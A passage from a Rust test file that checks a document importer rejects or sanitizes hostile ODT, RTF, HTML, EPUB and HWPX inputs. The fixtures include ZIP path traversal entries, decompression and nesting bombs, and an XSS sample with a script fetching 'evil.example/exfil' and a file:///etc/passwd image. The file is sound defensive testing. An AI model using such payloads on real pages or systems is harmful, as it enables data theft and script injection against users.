        r#"<office:document-content xmlns:office="{ODF_OFFICE_NS}" xmlns:text="{ODF_TEXT_NS}" xmlns:draw="{ODF_DRAW_NS}" xmlns:xlink="{ODF_XLINK_NS}" xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0"><office:body><office:text>{body}</office:text></office:body></office:document-content>"#
    );

    let traversal_zip = build_raw_odt_zip(&[
        (
            "mimetype",
            ODT_MIME.as_bytes(),
            zip::CompressionMethod::Stored,
        ),
        (
            "content.xml",
            content.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
        (
            "../secret.xml",
            b"<secret/>",
            zip::CompressionMethod::Deflated,
        ),
    ]);
    assert!(
        import_odt_to_package(&traversal_zip, &ImportOptions::default()).is_err(),
        "path traversal ZIP entry must be rejected"
    );

    let ext_and_js_odt = minimal_odt_with("", body, &[]);
    let res = import_odt_to_package(&ext_and_js_odt, &ImportOptions::default())
        .expect("external image and javascript link neutralized safely");
    assert!(
        res.package.external_targets().is_empty(),
        "unsafe external image or javascript URL leaked: {:?}",
        res.package.external_targets()
    );
    let mut paras = Vec::new();
    collect_kind(
        &res.package.main_part().root,
        NodeKind::Paragraph,
        &mut paras,
    );
    assert!(
        paras
            .iter()
            .any(|p| project_final_paragraph_text(p).contains("BadLink"))
    );
}

#[test]
fn odt_rejects_non_text_odf_mimetypes_ods_and_ott() {
    for bad_mime in [
        "application/vnd.oasis.opendocument.spreadsheet",
        "application/vnd.oasis.opendocument.text-template",
    ] {
        let zip = build_raw_odt_zip(&[
            (
                "mimetype",
                bad_mime.as_bytes(),
                zip::CompressionMethod::Stored,
            ),
            (
                "content.xml",
                b"<office:document-content/>",
                zip::CompressionMethod::Deflated,
            ),
        ]);
        let err = import_odt_to_package(&zip, &ImportOptions::default())
            .expect_err("non-ODT mimetype rejected");
        assert!(matches!(err, IoError::UnsupportedFormat(_)));
    }
}

#[test]
fn odt_repairs_malformed_meta_xml_without_losing_body() {
    let odt = minimal_odt_with(
        "",
        "<text:p>BodyIntact</text:p>",
        &[OdtWriteEntry {
            path: "meta.xml",
            bytes: format!(r#"<office:document-meta xmlns:office="{ODF_OFFICE_NS}" xmlns:meta="{ODF_META_NS}"><broken>"#).as_bytes(),
            media_type: "text/xml",
        }],
    );
    let res = import_odt_to_package(&odt, &ImportOptions::default())
        .expect("malformed meta.xml should warn and continue");
    assert!(
        !res.warnings.is_empty(),
        "expected warning for malformed meta.xml"
    );
    let mut paras = Vec::new();
    collect_kind(
        &res.package.main_part().root,
        NodeKind::Paragraph,
        &mut paras,
    );
    assert!(
        paras
            .iter()
            .any(|p| project_final_paragraph_text(p).contains("BodyIntact"))
    );
}

#[test]
fn m20_hostile_rtf_depth_bombs_invalid_unicode_and_truncated_pict() {
    // 1. Depth bomb strictly exceeding MAX_RTF_NESTING_DEPTH (64)
    let depth = MAX_RTF_NESTING_DEPTH + 4;
    let mut bomb = String::from(r"{\rtf1\ansi ");
    for _ in 0..depth {
        bomb.push('{');
    }
    bomb.push_str("deep");
    for _ in 0..depth {
        bomb.push('}');
    }
    bomb.push('}');
    let err = import_rtf_to_package(bomb.as_bytes(), &ImportOptions::default())
        .expect_err("deeply nested RTF must fail with LimitExceeded");
    assert!(
        matches!(err, IoError::LimitExceeded(_)),
        "expected LimitExceeded, got {err:?}"
    );

    // 2. Invalid \u surrogates, out-of-range codepoints, and truncated/odd-length \pict hex
    let hostile_rtf = concat!(
        r"{\rtf1\ansi\deff0 ",
        r"\u55296?\u57343?\u-1?\u999999? ",
        r"{\pict\pngblip\picw10\pich10 89504E470D0A1A0A00}",
        r"{\pict\jpegblip FFD8FFE}",
        r" SafeAfterHostile\par}"
    );
    let res = import_rtf_to_package(hostile_rtf.as_bytes(), &ImportOptions::default())
        .expect("invalid \\u and truncated \\pict must recover cleanly without panic");
    validate_package_invariants(&res.package).expect("valid package invariants");
    let mut paras = Vec::new();
    collect_kind(
        &res.package.main_part().root,
        NodeKind::Paragraph,
        &mut paras,
    );
    assert!(
        paras
            .iter()
            .any(|p| project_final_paragraph_text(p).contains("SafeAfterHostile"))
    );
}

#[test]
fn m20_hostile_html_strips_xss_scripts_iframes_and_remote_fetches() {
    let hostile_html = concat!(
        r#"<!DOCTYPE html><html><head><title>Hostile</title><script>alert('xss')</script></head><body>"#,
        r#"<script>fetch("https://evil.example/exfil")</script>"#,
        r#"<iframe src="https://evil.example/frame"></iframe>"#,
        r#"<p onclick="alert(1)" onmouseover="steal()">SafeBodyText</p>"#,
        r#"<p><a href="javascript:alert(1)">UnsafeJsLink</a></p>"#,
        r#"<p><img src="https://evil.example/tracker.png" alt="tracker"/><img src="file:///etc/passwd" alt="local"/></p>"#,
        r#"</body></html>"#
    );
    let res = import_html_to_package(hostile_html.as_bytes(), &ImportOptions::default())
        .expect("hostile HTML must sanitize cleanly");
    validate_package_invariants(&res.package).expect("valid HTML invariants");
    assert!(
        res.package.external_targets().is_empty(),
        "HTML importer leaked unsafe external targets: {:?}",
        res.package.external_targets()
    );
    let mut paras = Vec::new();
    collect_kind(
        &res.package.main_part().root,
        NodeKind::Paragraph,
        &mut paras,
    );
    let all_text: String = paras
        .iter()
        .map(|p| project_final_paragraph_text(p))
        .collect::<Vec<_>>()
        .join("\n");
    assert!(all_text.contains("SafeBodyText"));
    assert!(
        !all_text.contains("alert("),
        "script payload leaked into text"
    );
    assert!(
        !all_text.contains("exfil"),
        "script payload leaked into text"
    );
}

#[test]
fn m20_hostile_epub_rejects_encrypted_traversal_and_chapter_or_size_bombs() {
    // 1. Encrypted EPUB (`META-INF/encryption.xml`) -> UnsupportedFormat
    let container_xml = br#"<?xml version="1.0" encoding="UTF-8"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>"#;
    let opf_xml = br#"<?xml version="1.0" encoding="UTF-8"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Enc</dc:title></metadata><manifest><item id="c1" href="ch1.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c1"/></spine></package>"#;
    let ch1 = br#"<html xmlns="http://www.w3.org/1999/xhtml"><body><p>Secret</p></body></html>"#;

    let encrypted_epub = build_raw_odt_zip(&[
        (
            "mimetype",
            b"application/epub+zip",
            zip::CompressionMethod::Stored,
        ),
        (
            "META-INF/container.xml",
            container_xml,
            zip::CompressionMethod::Deflated,
        ),
        (
            "META-INF/encryption.xml",
            b"<encryption/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "OEBPS/content.opf",
            opf_xml,
            zip::CompressionMethod::Deflated,
        ),
        ("OEBPS/ch1.xhtml", ch1, zip::CompressionMethod::Deflated),
    ]);
    let enc_err = import_epub_to_package(&encrypted_epub, &ImportOptions::default())
        .expect_err("encrypted EPUB must be rejected");
    assert!(
        matches!(
            enc_err,
            IoError::Engine(EngineError::EncryptedDocumentUnsupported)
                | IoError::UnsupportedFormat(_)
        ),
        "expected EncryptedDocumentUnsupported or UnsupportedFormat, got {enc_err:?}"
    );

    // 2. ZIP path traversal (`../secret.xhtml`)
    let traversal_epub = build_raw_odt_zip(&[
        (
            "mimetype",
            b"application/epub+zip",
            zip::CompressionMethod::Stored,
        ),
        (
            "META-INF/container.xml",
            container_xml,
            zip::CompressionMethod::Deflated,
        ),
        (
            "OEBPS/content.opf",
            opf_xml,
            zip::CompressionMethod::Deflated,
        ),
        ("OEBPS/ch1.xhtml", ch1, zip::CompressionMethod::Deflated),
        (
            "../secret.xhtml",
            b"<html/>",
            zip::CompressionMethod::Deflated,
        ),
    ]);
    assert!(
        import_epub_to_package(&traversal_epub, &ImportOptions::default()).is_err(),
        "EPUB ZIP path traversal must be rejected"
    );

    // 3. Tight max_package_bytes bomb cap against compressed zeros
    let zero_payload = vec![b'a'; 128 * 1024];
    let bomb_epub = build_raw_odt_zip(&[
        (
            "mimetype",
            b"application/epub+zip",
            zip::CompressionMethod::Stored,
        ),
        (
            "META-INF/container.xml",
            container_xml,
            zip::CompressionMethod::Deflated,
        ),
        (
            "OEBPS/content.opf",
            opf_xml,
            zip::CompressionMethod::Deflated,
        ),
        (
            "OEBPS/ch1.xhtml",
            &zero_payload,
            zip::CompressionMethod::Deflated,
        ),
    ]);
    let tiny_limits = ResourceLimits {
        max_package_bytes: 16 * 1024,
        ..ResourceLimits::DEFAULT
    };
    assert!(
        import_epub_to_package(
            &bomb_epub,
            &ImportOptions {
                limits: tiny_limits,
                ..ImportOptions::default()
            }
        )
        .is_err(),
        "EPUB exceeding max_package_bytes must fail cleanly"
    );

    // 4. Spine chapter count exceeding MAX_EPUB_CHAPTERS
    let mut manifest = String::new();
    let mut spine = String::new();
    for idx in 0..=MAX_EPUB_CHAPTERS {
        manifest.push_str(&format!(
            r#"<item id="c{idx}" href="ch1.xhtml" media-type="application/xhtml+xml"/>"#
        ));
        spine.push_str(&format!(r#"<itemref idref="c{idx}"/>"#));
    }
    let big_opf = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Many</dc:title></metadata><manifest>{manifest}</manifest><spine>{spine}</spine></package>"#
    );
    let chapter_bomb_epub = build_raw_odt_zip(&[
        (
            "mimetype",
            b"application/epub+zip",
            zip::CompressionMethod::Stored,
        ),
        (
            "META-INF/container.xml",
            container_xml,
            zip::CompressionMethod::Deflated,
        ),
        (
            "OEBPS/content.opf",
            big_opf.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
        ("OEBPS/ch1.xhtml", ch1, zip::CompressionMethod::Deflated),
    ]);
    let ch_err = import_epub_to_package(&chapter_bomb_epub, &ImportOptions::default())
        .expect_err("excess EPUB spine chapters must be rejected");
    assert!(
        matches!(ch_err, IoError::LimitExceeded(_)),
        "expected LimitExceeded, got {ch_err:?}"
    );
}

#[test]
fn m20_malformed_odt_drop_cap_line_numbering_hyphenation_and_borders_clamp_safely() {
    let styles_inner = r##"
        <office:styles>
            <style:default-style style:family="paragraph">
                <style:paragraph-properties fo:hyphenation-ladder-count="9999"/>
                <style:text-properties fo:hyphenate="true" fo:hyphenation-remain-char-count="999999" fo:hyphenation-push-char-count="-4"/>
            </style:default-style>
            <style:style style:name="Standard" style:family="paragraph"/>
            <text:linenumbering-configuration text:number-lines="bogus" text:increment="0" text:offset="-20pt"/>
        </office:styles>
        <office:automatic-styles>
            <style:page-layout style:name="pmBad">
                <style:page-layout-properties fo:page-width="8.5in" fo:page-height="11in" fo:margin="1in" fo:border="999pt solid #123456" fo:padding="999pt" fo:background-color="not-a-color"/>
            </style:page-layout>
        </office:automatic-styles>
        <office:master-styles>
            <style:master-page style:name="Standard" style:page-layout-name="pmBad"/>
        </office:master-styles>
    "##;
    let body_inner = r##"
        <text:p text:style-name="PDropBad">MalformedDropCapText</text:p>
    "##;
    let content_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
        <office:document-content xmlns:office="{ODF_OFFICE_NS}" xmlns:style="{ODF_STYLE_NS}" xmlns:text="{ODF_TEXT_NS}" xmlns:fo="urn:oasis:names:tc:opendocument:xmlns:xsl-fo-compatible:1.0">
            <office:automatic-styles>
                <style:style style:name="PDropBad" style:family="paragraph" style:parent-style-name="Standard">
                    <style:paragraph-properties text:number-lines="false">
                        <style:drop-cap style:lines="-5" style:length="999" style:distance="NaNpt"/>
                    </style:paragraph-properties>
                </style:style>
            </office:automatic-styles>
            <office:body><office:text>{body_inner}</office:text></office:body>
        </office:document-content>"#
    );
    let styles_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
        <office:document-styles xmlns:office="{ODF_OFFICE_NS}" xmlns:style="{ODF_STYLE_NS}" xmlns:text="{ODF_TEXT_NS}" xmlns:fo="urn:oasis:names:tc:opendocument:xmlns:xsl-fo-compatible:1.0">
            {styles_inner}
        </office:document-styles>"#
    );
    let manifest_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
        <manifest:manifest xmlns:manifest="{ODF_MANIFEST_NS}" manifest:version="1.2">
            <manifest:file-entry manifest:full-path="/" manifest:media-type="{ODT_MIME}"/>
            <manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/>
            <manifest:file-entry manifest:full-path="styles.xml" manifest:media-type="text/xml"/>
        </manifest:manifest>"#
    );
    let bad_odt = build_raw_odt_zip(&[
        (
            "mimetype",
            ODT_MIME.as_bytes(),
            zip::CompressionMethod::Stored,
        ),
        (
            "content.xml",
            content_xml.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
        (
            "styles.xml",
            styles_xml.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
        (
            "META-INF/manifest.xml",
            manifest_xml.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
    ]);
    let res = import_odt_to_package(&bad_odt, &ImportOptions::default())
        .expect("malformed ODT M20 attributes should clamp safely");
    validate_package_invariants(&res.package).expect("valid ODT package invariants");
    assert!(!res.warnings.is_empty(), "expected clamping warnings");
    let mut paras = Vec::new();
    collect_kind(
        &res.package.main_part().root,
        NodeKind::Paragraph,
        &mut paras,
    );
    let combined: String = paras
        .iter()
        .map(|p| project_final_paragraph_text(p))
        .collect();
    assert!(
        combined.contains("MalformedDropCapText"),
        "expected full text across drop-cap and body paragraphs, got `{combined}`"
    );
}

#[test]
fn m20_hostile_hwpx_rejects_encrypted_ole2_traversal_zip_bomb_and_malformed_inputs() {
    let started = Instant::now();

    // 1. Encrypted HWPX manifest (`manifest:encryption-data`) -> EncryptedDocumentUnsupported
    let enc_manifest = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?><manifest:manifest xmlns:manifest="{HWPX_ODF_MANIFEST_NS}"><manifest:file-entry manifest:full-path="/" manifest:media-type="{HWPX_MIME}"/><manifest:file-entry manifest:full-path="Contents/section0.xml" manifest:media-type="application/xml"><manifest:encryption-data manifest:checksum-type="SHA256" manifest:checksum="abc"/></manifest:file-entry></manifest:manifest>"#
    );
    let enc_hwpx = build_raw_odt_zip(&[
        (
            "mimetype",
            HWPX_MIME.as_bytes(),
            zip::CompressionMethod::Stored,
        ),
        (
            "Contents/header.xml",
            b"<hh:head/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "Contents/section0.xml",
            b"<hs:sec/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "META-INF/manifest.xml",
            enc_manifest.as_bytes(),
            zip::CompressionMethod::Deflated,
        ),
    ]);
    let enc_err =
        import_hwpx_to_package(&enc_hwpx, &ImportOptions::default()).expect_err("encrypted hwpx");
    assert_eq!(
        enc_err,
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    );

    // 2. OLE2-wrapped .hwpx rejected directly and via auto-detect
    let ole2_err =
        import_hwpx_to_package(OLE2_MAGIC, &ImportOptions::default()).expect_err("ole2 as hwpx");
    assert_eq!(
        ole2_err,
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    );
    let auto_ole2_err = FormatRegistry::with_builtin_codecs()
        .import_with_auto_detect(OLE2_MAGIC, Some("hwpx"), None, &ImportOptions::default())
        .expect_err("auto-detect ole2 with hwpx extension");
    assert_eq!(
        auto_ole2_err,
        IoError::Engine(EngineError::EncryptedDocumentUnsupported)
    );

    // 3. ZIP path traversal (`../secret.xml`)
    let traversal_hwpx = build_raw_odt_zip(&[
        (
            "mimetype",
            HWPX_MIME.as_bytes(),
            zip::CompressionMethod::Stored,
        ),
        (
            "Contents/header.xml",
            b"<hh:head/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "Contents/section0.xml",
            b"<hs:sec/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "../secret.xml",
            b"<secret/>",
            zip::CompressionMethod::Deflated,
        ),
    ]);
    assert!(
        import_hwpx_to_package(&traversal_hwpx, &ImportOptions::default()).is_err(),
        "HWPX ZIP path traversal must be rejected"
    );

    // 4. Uncompressed ZIP bomb exceeding max_package_bytes
    let pad = vec![b' '; 64 * 1024];
    let bomb_hwpx = write_hwpx_zip(
        &[
            HwpxWriteEntry {
                path: "Contents/header.xml",
                bytes: b"<hh:head/>",
                media_type: "application/xml",
            },
            HwpxWriteEntry {
                path: "Contents/section0.xml",
                bytes: b"<hs:sec/>",
                media_type: "application/xml",
            },
            HwpxWriteEntry {
                path: "BinData/BIN0001.png",
                bytes: &pad,
                media_type: "image/png",
            },
        ],
        &ResourceLimits::DEFAULT,
        &CancellationToken::new(),
    )
    .expect("build hwpx bomb");
    let tight = ImportOptions {
        limits: ResourceLimits {
            max_package_bytes: 4096,
            ..ResourceLimits::DEFAULT
        },
        ..ImportOptions::default()
    };
    assert!(matches!(
        import_hwpx_to_package(&bomb_hwpx, &tight),
        Err(IoError::LimitExceeded(_))
    ));

    // 5. Missing header.xml, wrong mimetype, and malformed section XML fail cleanly
    let no_header = build_raw_odt_zip(&[
        (
            "mimetype",
            HWPX_MIME.as_bytes(),
            zip::CompressionMethod::Stored,
        ),
        (
            "Contents/section0.xml",
            b"<hs:sec/>",
            zip::CompressionMethod::Deflated,
        ),
    ]);
    assert!(import_hwpx_to_package(&no_header, &ImportOptions::default()).is_err());

    let bad_mime = build_raw_odt_zip(&[
        (
            "mimetype",
            b"application/vnd.oasis.opendocument.text",
            zip::CompressionMethod::Stored,
        ),
        (
            "Contents/header.xml",
            b"<hh:head/>",
            zip::CompressionMethod::Deflated,
        ),
        (
            "Contents/section0.xml",
            b"<hs:sec/>",
            zip::CompressionMethod::Deflated,
        ),
    ]);
    assert!(matches!(
        import_hwpx_to_package(&bad_mime, &ImportOptions::default()),
        Err(IoError::UnsupportedFormat(_))
    ));

    let bad_sec_xml = write_hwpx_zip(
        &[
            HwpxWriteEntry {
                path: "Contents/header.xml",
                bytes: b"<hh:head xmlns:hh=\"http://www.hancom.co.kr/hwpml/2011/head\"/>",
                media_type: "application/xml",
            },
            HwpxWriteEntry {
                path: "Contents/section0.xml",
                bytes: b"<hs:sec><broken>",
                media_type: "application/xml",
            },
        ],
        &ResourceLimits::DEFAULT,
        &CancellationToken::new(),
    )
    .expect("write malformed xml hwpx");
    assert!(import_hwpx_to_package(&bad_sec_xml, &ImportOptions::default()).is_err());

    assert!(
        started.elapsed() < Duration::from_secs(2),
        "hostile HWPX checks exceeded time budget"
    );
}
